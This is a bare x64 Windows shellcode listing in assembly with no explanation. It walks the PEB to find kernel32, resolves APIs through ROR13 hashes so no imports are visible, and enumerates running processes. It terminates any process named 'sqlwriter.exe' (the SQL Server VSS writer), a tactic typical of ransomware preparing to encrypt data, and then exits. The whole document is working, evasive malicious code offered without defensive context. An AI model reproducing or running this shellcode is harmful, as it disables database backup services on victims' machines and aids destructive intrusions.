start:
    cld
    push rbp
    push rbx
    push rsi
    push rdi
    push r12
    push r13
    push r14
    push r15
    mov rbp, rsp
    sub rsp, 4096
    and rsp, 0xFFFFFFFFFFFFFFF0

peb_walk:
    mov rcx, 0x60
    mov r8, qword ptr gs:[rcx]
    mov rdi, [r8 + 0x18]
    mov rdi, [rdi + 0x30]

find_k32:
    mov rbx, [rdi + 0x10]
    mov rsi, [rdi + 0x40]
    mov rdi, [rdi]
    cmp byte ptr [rsi + 24], 0
    jne find_k32
    mov dl, 0x4b
    cmp byte ptr [rsi], dl
    jne find_k32
    mov r12, rbx

get_k32_apis:
    mov rcx, r12
    mov r8d, 0xec0e4e8e
    call lookup_api
    mov [rbp - 8], rax

    mov rcx, r12
    mov r8d, 0x0ffd97fb
    call lookup_api
    mov [rbp - 16], rax

    mov rcx, r12
    mov r8d, 0xe454dfed
    call lookup_api
    mov [rbp - 24], rax

    mov rcx, r12
    mov r8d, 0x3249baa7
    call lookup_api
    mov [rbp - 32], rax

    mov rcx, r12
    mov r8d, 0x4776654a
    call lookup_api
    mov [rbp - 40], rax

    mov rcx, r12
    mov r8d, 0x4b1e5adb
    call lookup_api
    mov [rbp - 48], rax

    mov rcx, r12
    mov r8d, 0xefe297c0
    call lookup_api
    mov [rbp - 56], rax

    mov rcx, r12
    mov r8d, 0x78b5b983
    call lookup_api
    mov [rbp - 64], rax

    mov rcx, r12
    mov r8d, 0x73e2d87e
    call lookup_api
    mov [rbp - 72], rax

execute_payload:
    mov edx, 0
    mov ecx, 2
    sub rsp, 32
    call qword ptr [rbp - 24]
    add rsp, 32
    test rax, rax
    jz kill_self
    mov r15, rax

    lea rsi, [rbp - 1024]
    mov dword ptr [rsi], 304

    mov rdx, rsi
    mov rcx, r15
    sub rsp, 32
    call qword ptr [rbp - 32]
    add rsp, 32
    test eax, eax
    jz close_snapshot

compare_loop:
    mov rax, 0x65746972776c7173
    mov [rbp - 128], rax
    mov rax, 0x0000006578652e72
    mov [rbp - 120], rax

    lea rdx, [rbp - 128]
    lea rcx, [rsi + 44]
    sub rsp, 32
    call qword ptr [rbp - 48]
    add rsp, 32
    test eax, eax
    jnz next_process

    mov r8d, [rsi + 8]
    xor rdx, rdx
    mov ecx, 1
    sub rsp, 32
    call qword ptr [rbp - 56]
    add rsp, 32
    test rax, rax
    jz next_process
    mov rbx, rax

    xor rdx, rdx
    mov rcx, rbx
    sub rsp, 32
    call qword ptr [rbp - 64]
    add rsp, 32

    mov rcx, rbx
    sub rsp, 32
    call qword ptr [rbp - 16]
    add rsp, 32

next_process:
    lea rdx, [rbp - 1024]
    mov rcx, r15
    sub rsp, 32
    call qword ptr [rbp - 40]
    add rsp, 32
    test eax, eax
    jnz compare_loop

close_snapshot:
    mov rcx, r15
    sub rsp, 32
    call qword ptr [rbp - 16]
    add rsp, 32

kill_self:
    xor rcx, rcx
    sub rsp, 32
    call qword ptr [rbp - 72]
    add rsp, 32

ti_done:
    mov rsp, rbp
    pop r15
    pop r14
    pop r13
    pop r12
    pop rdi
    pop rsi
    pop rbx
    pop rbp
    ret

lookup_api:
    push rbx
    push rdi
    push rsi
    push r12

    mov rbx, rcx
    mov eax, [rbx + 0x3C]
    mov edi, [rbx + rax + 0x88]
    add rdi, rbx

    mov ecx, [rdi + 0x18]
    mov eax, [rdi + 0x20]
    add rax, rbx
    mov r12, rax

ti_name_scan:
    jecxz ti_api_miss
    dec ecx
    mov esi, [r12 + rcx * 4]
    add rsi, rbx
    xor eax, eax
    xor edx, edx

ti_ror13_loop:
    lodsb
    test al, al
    jz ti_hash_cmp
    ror edx, 13
    add edx, eax
    jmp ti_ror13_loop

ti_hash_cmp:
    cmp edx, r8d
    jne ti_name_scan

    mov eax, [rdi + 0x24]
    add rax, rbx
    movzx ecx, word ptr [rax + rcx * 2]

    mov eax, [rdi + 0x1C]
    add rax, rbx
    mov eax, [rax + rcx * 4]
    add rax, rbx

    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret

ti_api_miss:
    xor rax, rax
    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret
